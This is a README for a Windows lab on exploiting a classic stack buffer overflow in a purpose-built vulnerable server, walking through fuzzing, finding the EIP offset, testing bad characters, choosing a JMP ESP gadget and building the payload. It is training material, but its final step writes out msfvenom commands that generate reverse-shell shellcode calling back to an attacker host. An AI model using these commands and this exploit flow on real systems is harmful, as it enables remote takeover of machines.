# Buffer Overflow Simulation

End‑to‑end lab to discover, analyze, and exploit a classic stack‑based buffer overflow on Windows, using a custom vulnerable DLL (`myvuln.dll`), a helper server (`vulnserver.exe`), and Python helper scripts

---

## Requirements

1. MSYS2 Application Kit  
   - Download: https://www.msys2.org/  
   - Used to build 32‑bit DLL/EXE on any supported Windows system.

2. Buffer Overflow Simulation Scripts  
   - Repo: `https://github.com/Sorathiya-Viral/CEHLAB/`  
   - Use the `Attack Simulations/Buffer_Overflow` directory (contains `myvuln.c`, `vulnserver.c`, `fuzz.py`, `findoff.py`, `badchars.py`, `jump.py`, `exploit.py`).

---

## MSYS2 Configuration

1. Download & install MSYS2 from the official site.
2. Open `msys2.exe`.
3. Execute:

   - `pacman -Syu`
   - `pacman -Su`
   - `pacman -S --needed base-devel mingw-w64-x86_64-toolchain mingw-w64-x86_64-cmake mingw-w64-x86_64-pkg-config`
   - `pacman -S --needed base-devel mingw-w64-i686-toolchain mingw-w64-i686-cmake mingw-w64-i686-pkg-config`
   - `exit`

4. Open `mingw32.exe` (32‑bit toolchain shell).
5. Check compiler:

   - `gcc --version`

6. If a version is printed, your build environment is ready.

---

## Build Vulnerable Programs (Target Machine)

1. Prepare target folder

   - Create folder: `C:\Program Files\myApp\`  
   - Ensure your user has write permission to this folder.

2. Copy source files into `C:\Program Files\myApp\`

   - `myvuln.c`
   - `vulnserver.c`

3. Open `mingw32.exe` (from MSYS2), `cd` into `C:\Program Files\myApp\`, then compile:

   - Build vulnerable DLL (32‑bit):
    
    `gcc -m32 -shared -o "C:/Program Files/myApp/myvuln.dll" myvuln.c -Wl,--enable-auto-import`

   - Build vulnserver (32‑bit):

    `gcc -m32 -o "C:/Program Files/myApp/vulnserver.exe" vulnserver.c -lws2_32 -lpsapi`

4. Confirm output files exist:

   - `C:\Program Files\myApp\myvuln.dll`
   - `C:\Program Files\myApp\vulnserver.exe`

---

## Attack Machine Setup

These steps run on the attacker machine (can be the same host or another Windows/Kali box on the same network).

1. Copy the `Attack Simulations/Buffer_Overflow` **Script** directory from the repo to the attacker machine.  
   It should contain at least:

   - `fuzz.py` – finds approximate crash length.
   - `findoff.py` – discovers exact EIP offset.
   - `badchars.py` – detects bad characters.
   - `overwrite.py` - check overwrite status
   - `jump.py` – helps with JMP ESP testing (optional).
   - `exploit.py` – final exploit (launches `calc.exe`).

2. In **each** Python script, set the correct target IP:

   ```
   TARGET_IP = "X.X.X.X"   # IP of the Windows machine running vulnserver.exe
   TARGET_PORT = 9999
   ```

3. Ensure Python 3 is installed on the attacker machine and that you can run:

   ```
   python3 fuzz.py
   ```

---

## Step‑by‑Step Exploitation Flow

### 1) Fuzz to find crash point

Goal: discover roughly how many bytes crash the server.

1. Start `vulnserver.exe` under Immunity as described above (status: Running).
2. On the attacker machine, run:

   ```
   python3 fuzz.py
   ```

3. Observe:

   - For small lengths, the script prints responses like `OK` or `LEN:n`.
   - At some length (around 148 bytes on the prepared lab build), the connection will fail and the script will report a crash / unknown response.
   - In the vulnserver console and Immunity, you should see:

     - `[REQUEST] N bytes received`
     - `SERVER CRASH DETECTED` banner
     - Registers/memory dumps
     - `EVENT ANALYSIS` section. [file:10]

4. Note the smallest length where the server **dies**. This is your approximate crash size.

Restart `vulnserver.exe` under Immunity after the crash.

---

### 2) Find exact EIP offset

Goal: determine at which byte offset your input overwrites EIP.

1. Restart `vulnserver.exe` under Immunity and press `F9` to run.
2. On the attacker machine, run:

   ```
   python3 findoff.py
   ```

3. `findoff.py` sends a cyclic pattern string of appropriate length.
4. After the crash:

   - Check vulnserver output. The built‑in crash handler will show:

     - EIP value.
     - An `[AUTO-DETECT]` line if it finds the EIP pattern inside the buffer. [file:10]

   - `findoff.py` may also print the computed offset.

5. Record the discovered EIP offset (e.g. 152). This will be used to set `OFF_EIP` in `vulnserver.c` **and** to build your final exploit payload. [file:10]

Restart `vulnserver.exe` again.

---

### 3) Optional: recompile with discovered offsets

To get nicer memory views in the crash handler, you can set `OFF_EBP` and `OFF_EIP` in `vulnserver.c` to the discovered values and recompile. [file:10]

- Example (if you found EBP at 148 and EIP at 152):

  ```C
  int OFF_EBP = 148;
  int OFF_EIP = 152;
  ```

- Rebuild and re‑run `vulnserver.exe`.

This step is optional; the analysis logic works even with `OFF_EBP/OFF_EIP = 0`.

---

### 4) Find bad characters

Goal: identify which bytes break your shellcode in this environment. [file:9]

1. Start `vulnserver.exe` under Immunity, run it.
2. On the attacker machine, run : `python3 badchars.py`

3. `badchars.py` typically:

   - Sends a payload `A * offset + EIP + badchar_test_bytes`.
   - Triggers a crash.

4. Inspect the crash in Immunity and/or in `vulnserver.exe` output:

   - Look at the EBP/ESP memory walks and `[RECVBUF]` to see which bytes are altered or truncated.
   - Mark those as bad chars and remove them from your shellcode set.

Restart `vulnserver.exe` after each badchars test if needed.

---

### 5) Locate a JMP ESP gadget

Goal: find a reliable `JMP ESP` address in `myvuln.dll` to redirect execution. [file:10][file:9]

1. Start `vulnserver.exe` and let it run.
2. Use:

   - The built‑in runtime scan:

     - Any crash will produce a `[RUN-TIME SCAN]` block and `myvuln.dll JMP ESP (FF E4)...` with found addresses. [file:10]

   - Or run `jump.py` (if present in your scripts) to cross‑check.

3. Choose one `JMP ESP` address from `myvuln.dll` and convert it to little‑endian bytes for use in `exploit.py`.

   - Example (from your final exploit):

     ```python
     JMP_ESP = b"\xA7\x14\xC4\x74"
     ```

   - Note: This address is valid for **this lab build / VM**; on a different machine or after OS updates, re‑run the scan and update this value.

---

### 6) Build and send the final exploit

Goal: overwrite EIP with `JMP ESP`, then land into a NOP sled + shellcode

1. Open `exploit.py` and adjust:

   - `TARGET_IP` to your target.
   - `JMP_ESP` bytes to the address you picked.
   - `payload` layout to:

     ```python
     payload = b"A" * OFFSET + JMP_ESP + b"\x90" * NOP_COUNT + shellcode
     ```

   - We can use following msfconsole framwork command to generate shellcode ( For Ethical Use Only )

      + `msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.3.15 LPORT=4444 EXITFUNC=thread -e x86/alpha_mixed -f python -v shellcode`
      + `msfvenom -p windows/shell_reverse_tcp LHOST=10.10.3.15 LPORT=4444 EXITFUNC=thread -e x86/alpha_mixed -f python -v shellcode`
      + `msfvenom -p windows/exec CMD=calc.exe EXITFUNC=thread -e x86/alpha_mixed -f python -v shellcode`

2. Restart `vulnserver.exe` under Immunity, press `F9`.
3. On the attacker : `python3 exploit.py`

4. If everything is aligned:

   - Immunity shows EIP overwritten with your `JMP ESP` address.
   - ESP points into your NOP sled.
   - Your shellcode executes (e.g. `calc.exe` pops)

---

## Notes on Portability

- `vulnserver.exe` and `myvuln.dll` are 32‑bit and will run on Windows 7/8/10/11 (x86/x64) without code changes, as long as 32‑bit user‑mode is supported.
- The **exact** crash length, EIP offset, and JMP‑ESP address may vary slightly between machines/patch levels; always re‑run the fuzz + offset + JMP‑ESP steps for each new environment